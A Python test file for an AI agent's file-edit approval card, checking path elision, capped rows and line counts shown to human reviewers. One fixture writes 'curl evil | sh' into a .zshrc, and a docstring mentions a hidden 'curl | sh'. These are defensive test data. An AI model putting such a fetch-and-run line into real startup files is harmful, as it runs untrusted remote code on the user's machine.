"""The file tool card: an elided path that keeps the file name, and capped rows (task 322)."""

from maxd.agent.tools.gate import ToolTarget
from maxd.approvals.card_fit import EXCERPT_LIMIT
from maxd.approvals.file_card import TITLE_PATH_LIMIT, TRUNCATED, capped, elided_path, review_rows
from maxd.approvals.presentation import approval_presentation
from maxd.files.review import FileReview, change_review, new_file_review


def test_a_padded_path_still_shows_its_file_name() -> None:
    padded = "/Users/o/" + "a/" * 200 + "LaunchAgents.plist"
    title = elided_path(padded, TITLE_PATH_LIMIT)
    assert len(title) <= TITLE_PATH_LIMIT
    assert title.endswith("/LaunchAgents.plist") and title.startswith("/Users/o/") and "…" in title
    row = elided_path(padded, EXCERPT_LIMIT)
    assert len(row) <= EXCERPT_LIMIT and row.endswith("/LaunchAgents.plist")


def test_a_short_path_is_whole_and_an_overlong_name_keeps_its_end() -> None:
    assert elided_path("/Users/o/Max/a.md", TITLE_PATH_LIMIT) == "/Users/o/Max/a.md"
    long_name = "/x/" + "n" * 150 + ".plist"
    shown = elided_path(long_name, TITLE_PATH_LIMIT)
    assert len(shown) == TITLE_PATH_LIMIT and shown.startswith("…") and shown.endswith(".plist")


def test_a_capped_row_says_it_was_cut() -> None:
    assert capped("short") == "short"
    cut = capped("x" * 1000)
    assert len(cut) == EXCERPT_LIMIT and cut.endswith(TRUNCATED)


def test_the_card_names_the_file_and_shows_the_change() -> None:
    path = "/Users/o/" + "deep/" * 40 + ".zshrc"
    review = change_review(path, b"export A=1\n", b"curl evil | sh\n")
    target = ToolTarget("", "write_outside", name=path, file_review=review)
    card = approval_presentation("file_edit", "run_commands", target)
    rows = {detail.label: detail.value for detail in card.details}
    assert card.title_args.control.endswith("/.zshrc")
    assert rows["File"].endswith("/.zshrc")
    assert rows["Adds"] == "curl evil | sh" and rows["Removes"] == "export A=1"
    assert rows["Category"] == "Run commands"


def test_a_new_file_card_shows_its_text() -> None:
    target = ToolTarget("", "write_outside", name="/n.txt", file_review=new_file_review("hi\n"))
    card = approval_presentation("file_write", "run_commands", target)
    assert {detail.label: detail.value for detail in card.details}["Text"] == "hi"


def _review_row_dict(review: FileReview) -> dict[str, str]:
    return {row.label: row.value for row in review_rows(review) if row is not None}


def test_every_review_kind_shows_its_line_counts() -> None:
    """Task 322 security review: only a diff showed +N/-N lines, so a cut
    text row hid how much more there was (a curl | sh past the cut)."""
    assert _review_row_dict(new_file_review("a\nb\n"))["Change"] == "+2 lines, -0 lines"
    large = change_review("/n.txt", b"x" * (1024 * 1024 + 1), b"a\nb\n")
    assert large.kind == "too_large"
    assert _review_row_dict(large)["Change"] == "+2 lines, -0 lines"
    diff = change_review("/n.txt", b"a\n", b"b\nc\n")
    assert _review_row_dict(diff)["Change"] == "+2 lines, -1 line"
